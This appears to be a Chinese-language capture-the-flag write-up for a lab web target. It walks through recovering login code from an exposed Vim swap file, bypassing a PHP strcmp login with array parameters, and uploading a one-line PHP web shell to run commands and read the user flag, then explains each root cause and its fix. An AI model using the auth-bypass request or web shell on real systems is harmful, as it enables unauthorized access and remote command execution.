# Base Web — Writeup

## 1. 确认公开入口与运行时

本题从靶机初始状态开始。将 `TARGET_IP` 替换为当前实例的靶机 IP；入口使用 HTTP/80：

~~~bash
$ TARGET_IP=10.10.10.10
$ TARGET="http://$TARGET_IP:80"
$ curl -i "$TARGET/"
HTTP/1.1 200 OK
~~~

检查登录目录，确认 Apache 目录列表暴露了登录处理程序及 Vim 交换文件：

~~~bash
$ curl -i "$TARGET/login/"
HTTP/1.1 200 OK
Index of /login/
login.php
config.php
login.php.swp
~~~

再查看 PHP 登录页面的响应头，确认目标运行时属于 PHP 7.2：

~~~bash
$ curl -sSI "$TARGET/login/login.php" | grep -i '^X-Powered-By:'
~~~

## 2. 从 Vim 交换文件恢复登录逻辑

下载公开的 Vim swap file。该文件保存的字符串顺序与源文件行序相反，使用 `tac` 还原：

~~~bash
$ curl -fsS -o login.php.swp "$TARGET/login/login.php.swp"
$ strings login.php.swp | tac
<?php
session_start();
if (!empty($_POST['username']) && !empty($_POST['password'])) {
    require('config.php');
    if (strcmp($username, $_POST['username']) == 0) {
        if (strcmp($password, $_POST['password']) == 0) {
            $_SESSION['user_id'] = 1;
            header("Location: /upload.php");
            exit;
        }
    }
}
~~~

关键点是：用户名和密码都交给 `strcmp()` 比较，调用方使用宽松比较 `== 0`，但没有先验证 POST 参数必须是字符串。

## 3. 利用 PHP 7.2 的参数类型处理绕过认证

`strcmp()` 的参数应为字符串。PHP 7.2 收到数组参数时会产生 warning，并返回 `NULL`。在 PHP 的宽松比较规则下，`NULL == 0` 为真，因此数组参数可能让两次比较都通过。

使用 `username[]` 和 `password[]` 让 PHP 将参数解析为数组。保留 Cookie，以便后续请求复用登录 Session：

~~~bash
$ curl -i -c cookies.txt -b cookies.txt \
    --data-urlencode 'username[]=admin' \
    --data-urlencode 'password[]=anything' \
    "$TARGET/login/login.php"
HTTP/1.1 302 Found
Location: /upload.php
~~~

确认已进入受保护的上传页面：

~~~bash
$ curl -i -b cookies.txt "$TARGET/upload.php"
HTTP/1.1 200 OK
~~~

## 4. 通过真实上传功能执行 PHP

创建一个仅用于当前实验环境的 PHP 命令执行文件：

~~~php
<?php echo system($_REQUEST['cmd']); ?>
~~~

保存为 `shell.php`，通过页面使用的 `upload` 字段提交 multipart 文件：

~~~bash
$ cat > shell.php <<'PHP'
<?php echo system($_REQUEST['cmd']); ?>
PHP
$ curl -i -b cookies.txt \
    -F 'upload=@shell.php;type=application/x-php' \
    "$TARGET/upload.php"
HTTP/1.1 200 OK
Your file has been uploaded successfully.
~~~

上传成功的响应没有直接给出文件 URL。使用较完整的 Web 内容字典枚举新目录；较短的字典可能漏掉以下划线开头的目录：

~~~bash
$ gobuster dir -u "$TARGET" -w /usr/share/wordlists/dirb/big.txt
/_uploaded/ (Status: 200)
~~~

请求上传文件，验证命令由哪个账户执行：

~~~bash
$ curl -fsS --get --data-urlencode 'cmd=id -un' \
    "$TARGET/_uploaded/shell.php"
www-data
~~~

这证明上传文件被 Apache 作为 PHP 执行，而不只是保存为静态文件。

## 5. 读取 User Flag

当前镜像中 `/home/john` 为 `0755`，`user.txt` 为 `0644`，所以 Web 服务账户能够读取该文件。通过已上传的 PHP 文件执行：

~~~bash
$ curl -fsS --get --data-urlencode 'cmd=cat /home/john/user.txt' \
    "$TARGET/_uploaded/shell.php"
TTP{...}
~~~

提交当前实例实际返回的完整 User Flag。`TTP{...}` 只是输出占位符。

## 漏洞根因与修复

### 认证绕过

- 登录处理程序没有验证 `username` 和 `password` 的输入类型。
- `strcmp()` 收到数组参数时会发出 warning 并返回 `NULL`。
- 调用方使用宽松比较 `== 0`，使错误类型的返回值被当作匹配。
- 应先使用 `is_string()` 验证输入，再进行严格比较；不要将未经验证的数组传给字符串比较函数。

### Vim 交换文件暴露

登录目录启用了目录列表，Web 根目录中还保留了 `login.php.swp`。应关闭生产环境不必要的目录列表，并从 Web 可访问目录移除编辑器临时文件、备份文件和源码副本。

### 不安全文件上传

当前上传处理程序使用 `move_uploaded_file()` 保存文件，但没有验证扩展名、MIME 类型或文件内容；上传目录又位于 Web 根目录并允许 PHP 执行。应使用严格允许列表验证文件内容，将上传文件存储在 Web 根目录之外，并禁止上传目录执行脚本。

## 当前镜像与原题公开资料的差异

当前 Lab 使用真实 PHP 7.2、Apache、Session 和 multipart 文件上传，不是模拟认证接口或模拟上传 API。与部分原题公开 Writeup 不同，当前镜像将 `/home/john` 设置为 `0755`、`user.txt` 设置为 `0644`，因此 `www-data` 可以直接读取 User Flag。请以当前实例的实际文件权限和 HTTP 响应为准。

当前自动化验收使用 HTTP 请求执行命令并读取结果，不需要反向 Shell。命令仍由上传到真实 Apache/PHP 服务的文件执行。

## 参考资料

- CyberAlp0，*HTB Labs — Tier 2 — Base Machine Walkthrough*：https://www.cyberskii.com/en/blog/htb-labs-tier-2-base-machine-walkthrough-by-cyberalp0
- PHP Manual，*strcmp*：https://www.php.net/manual/en/function.strcmp.php
- PHP Manual，*Comparisons*：https://www.php.net/manual/en/types.comparisons.php
- PHP Manual，*Internal (built-in) functions*：https://www.php.net/manual/en/functions.internal.php
- PHP RFC，*Consistent type errors for internal functions*：https://wiki.php.net/rfc/consistent_type_errors
